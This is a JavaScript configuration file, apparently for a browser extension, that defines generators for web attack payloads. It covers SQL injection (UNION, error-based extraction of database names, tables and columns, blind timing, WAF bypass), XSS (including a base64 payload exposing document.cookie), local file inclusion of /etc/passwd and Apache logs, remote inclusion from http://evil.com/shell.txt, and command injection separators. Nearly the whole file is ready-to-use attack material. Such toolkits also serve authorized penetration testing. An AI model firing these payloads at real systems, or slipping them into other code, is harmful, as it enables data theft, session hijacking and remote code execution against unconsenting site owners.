// config/payloads.js - Configuración centralizada de payloads

const PayloadConfig = {
  
  // ============================================
  // SQL INJECTION PAYLOADS
  // ============================================
  sql: {
    union: {
      basic: {
        name: 'Union Basic',
        description: 'Basic UNION SELECT payload',
        generate: (columns = 10) => {
          const cols = Array.from({length: columns}, (_, i) => i + 1).join(',');
          return `+UNION+ALL+SELECT+${cols}`;
        }
      },
      null: {
        name: 'Union with NULL',
        description: 'UNION SELECT with NULL values',
        generate: (columns = 10) => {
          const cols = Array.from({length: columns}, () => 'NULL').join(',');
          return `+UNION+SELECT+${cols}`;
        }
      },
      orderBy: {
        name: 'Order By',
        description: 'Find number of columns',
        generate: (num = 1) => `+ORDER+BY+${num}--`
      }
    },
    
    errorBased: {
      basic: {
        name: 'Error Based Basic',
        description: 'Basic error-based injection',
        generate: () => '+OR+1+GROUP+BY+CONCAT_WS(0x3a,VERSION(),FLOOR(RAND(0)*2))+HAVING+MIN(0)+OR+1'
      },
      database: {
        name: 'Extract Database',
        description: 'Extract database name using error',
        generate: () => '+AND(SELECT+1+FROM+(SELECT+COUNT(*),CONCAT((SELECT(SELECT+CONCAT(CAST(DATABASE()+AS+CHAR),0x7e))+FROM+INFORMATION_SCHEMA.TABLES+WHERE+table_schema=DATABASE()+LIMIT+0,1),FLOOR(RAND(0)*2))x+FROM+INFORMATION_SCHEMA.TABLES+GROUP+BY+x)a)'
      },
      version: {
        name: 'Extract Version',
        description: 'Extract MySQL version',
        generate: () => '+AND(SELECT+1+FROM(SELECT+COUNT(*),CONCAT((SELECT+(SELECT+CONCAT(CAST(VERSION()+AS+CHAR),0x7e))+FROM+INFORMATION_SCHEMA.TABLES+LIMIT+0,1),FLOOR(RAND(0)*2))x+FROM+INFORMATION_SCHEMA.TABLES+GROUP+BY+x)a)+AND+1=1'
      }
    },
    
    booleanBased: {
      basic: {
        name: 'Boolean Basic',
        description: 'Basic boolean injection',
        generate: () => "+AND+1=1--"
      },
      false: {
        name: 'Boolean False',
        description: 'False condition',
        generate: () => "+AND+1=2--"
      },
      substring: {
        name: 'Substring Extraction',
        description: 'Extract data character by character',
        generate: (position = 1, char = 'a') => `+AND+SUBSTRING((SELECT+DATABASE()),${position},1)='${char}'--`
      }
    },
    
    timeBased: {
      mysql: {
        name: 'MySQL Sleep',
        description: 'Time-based blind injection',
        generate: (seconds = 5) => `+AND+SLEEP(${seconds})--`
      },
      mssql: {
        name: 'MSSQL Waitfor',
        description: 'MSSQL time delay',
        generate: (seconds = 5) => `+WAITFOR+DELAY+'0:0:${seconds}'--`
      },
      postgresql: {
        name: 'PostgreSQL pg_sleep',
        description: 'PostgreSQL time delay',
        generate: (seconds = 5) => `+AND+pg_sleep(${seconds})--`
      }
    },
    
    information: {
      version: {
        name: 'Version Info',
        description: 'Get database version',
        generate: () => 'CONCAT_WS(0x203a20,USER(),DATABASE(),VERSION())'
      },
      databases: {
        name: 'List Databases',
        description: 'Extract all database names',
        generate: () => '(SELECT+GROUP_CONCAT(schema_name+SEPARATOR+0x3c62723e)+FROM+INFORMATION_SCHEMA.SCHEMATA)'
      },
      tables: {
        name: 'List Tables',
        description: 'Extract tables from database',
        generate: (dbName = 'DATABASE()') => {
          let dbHex = '0x';
          if (dbName === 'DATABASE()') {
            return `(SELECT+GROUP_CONCAT(table_name+SEPARATOR+0x3c62723e)+FROM+INFORMATION_SCHEMA.TABLES+WHERE+TABLE_SCHEMA=${dbName})`;
          }
          for (let i = 0; i < dbName.length; i++) {
            dbHex += dbName.charCodeAt(i).toString(16);
          }
          return `(SELECT+GROUP_CONCAT(table_name+SEPARATOR+0x3c62723e)+FROM+INFORMATION_SCHEMA.TABLES+WHERE+TABLE_SCHEMA=${dbHex})`;
        }
      },
      columns: {
        name: 'List Columns',
        description: 'Extract columns from table',
        generate: (tableName) => {
          let tblHex = '0x';
          if (!tableName) return '[INSERT_TABLE_NAME]';
          for (let i = 0; i < tableName.length; i++) {
            tblHex += tableName.charCodeAt(i).toString(16);
          }
          return `(SELECT+GROUP_CONCAT(column_name+SEPARATOR+0x3c62723e)+FROM+INFORMATION_SCHEMA.COLUMNS+WHERE+TABLE_NAME=${tblHex})`;
        }
      }
    },
    
    wafBypass: {
      comments: {
        name: 'MySQL Comments',
        description: 'Bypass WAF using MySQL comments',
        generate: (text) => {
          return `/*${text.replace(/ /g, '/**/')}*/`;
        }
      },
      versionComment: {
        name: 'Version Specific',
        description: 'Version-specific comment bypass',
        generate: (text) => {
          return `/*!50000${text.replace(/ /g, '+')}*/`;
        }
      },
      caseManipulation: {
        name: 'Case Manipulation',
        description: 'Mixed case to bypass filters',
        generate: (text) => {
          let result = '';
          for (let i = 0; i < text.length; i++) {
            result += i % 2 === 0 ? text[i].toLowerCase() : text[i].toUpperCase();
          }
          return result.replace(/ /g, '/*&a=*/');
        }
      },
      encoding: {
        name: 'URL Encoding',
        description: 'Double URL encoding',
        generate: (text) => {
          return encodeURIComponent(encodeURIComponent(text));
        }
      }
    }
  },

  // ============================================
  // XSS PAYLOADS
  // ============================================
  xss: {
    basic: {
      alert: {
        name: 'Basic Alert',
        description: 'Simple alert box',
        generate: () => '<script>alert(1)</script>'
      },
      img: {
        name: 'IMG Tag',
        description: 'Image tag with onerror',
        generate: () => '<img src=x onerror=alert(1)>'
      },
      svg: {
        name: 'SVG Tag',
        description: 'SVG with onload',
        generate: () => '<svg/onload=alert(1)>'
      }
    },
    
    advanced: {
      domBased: {
        name: 'DOM Based',
        description: 'DOM-based XSS',
        generate: () => '<img src=x onerror="eval(atob(\'YWxlcnQoMSk=\'))">'
      },
      stored: {
        name: 'Stored XSS',
        description: 'Persistent XSS payload',
        generate: () => '<script>document.write("<img src=x onerror=alert(1)>")</script>'
      },
      reflected: {
        name: 'Reflected',
        description: 'Reflected XSS payload',
        generate: () => '"><script>alert(String.fromCharCode(88,83,83))</script>'
      }
    },
    
    bypass: {
      noScript: {
        name: 'No Script Tag',
        description: 'XSS without script tags',
        generate: () => '<img src=x onerror=alert`1`>'
      },
      encoded: {
        name: 'Encoded',
        description: 'Base64 encoded payload',
        generate: () => '<script>eval(atob("YWxlcnQoZG9jdW1lbnQuY29va2llKQ=="))</script>'
      },
      polyglot: {
        name: 'Polyglot',
        description: 'Universal XSS payload',
        generate: () => 'javascript:"/*\'/*`/*--></noscript></title></textarea></style></template></noembed></script><html \" onmouseover=/*&lt;svg/*/onload=alert()//'
      }
    }
  },

  // ============================================
  // LFI/RFI PAYLOADS
  // ============================================
  fileInclusion: {
    lfi: {
      basic: {
        name: 'Basic LFI',
        description: 'Local file inclusion',
        generate: () => '../../../../etc/passwd'
      },
      nullByte: {
        name: 'Null Byte',
        description: 'LFI with null byte',
        generate: () => '../../../../etc/passwd%00'
      },
      wrapper: {
        name: 'PHP Wrapper',
        description: 'PHP wrapper LFI',
        generate: () => 'php://filter/convert.base64-encode/resource=index.php'
      },
      logPoisoning: {
        name: 'Log Poisoning',
        description: 'Apache log poisoning',
        generate: () => '../../../../var/log/apache2/access.log'
      }
    },
    
    rfi: {
      basic: {
        name: 'Basic RFI',
        description: 'Remote file inclusion',
        generate: (url = 'http://evil.com/shell.txt') => url
      },
      phpInput: {
        name: 'PHP Input',
        description: 'PHP input wrapper',
        generate: () => 'php://input'
      }
    }
  },

  // ============================================
  // COMMAND INJECTION PAYLOADS
  // ============================================
  commandInjection: {
    basic: {
      semicolon: {
        name: 'Semicolon',
        description: 'Command separator',
        generate: (cmd = 'whoami') => `; ${cmd}`
      },
      pipe: {
        name: 'Pipe',
        description: 'Pipe command',
        generate: (cmd = 'whoami') => `| ${cmd}`
      },
      and: {
        name: 'AND Operator',
        description: 'AND command',
        generate: (cmd = 'whoami') => `&& ${cmd}`
      },
      or: {
        name: 'OR Operator',
        description: 'OR command',
        generate: (cmd = 'whoami') => `|| ${cmd}`
      }
    },
    
    blind: {
      sleep: {
        name: 'Sleep',
        description: 'Blind injection with sleep',
        generate: (seconds = 5) => `; sleep ${seconds}`
      },
      ping: {
        name: 'Ping',
        description: 'Blind injection with ping',
        generate: (count = 5) => `; ping -c ${count} 127.0.0.1`
      }
    }
  }
};

// Exportar para uso en la extensión
if (typeof module !== 'undefined' && module.exports) {
  module.exports = PayloadConfig;
}
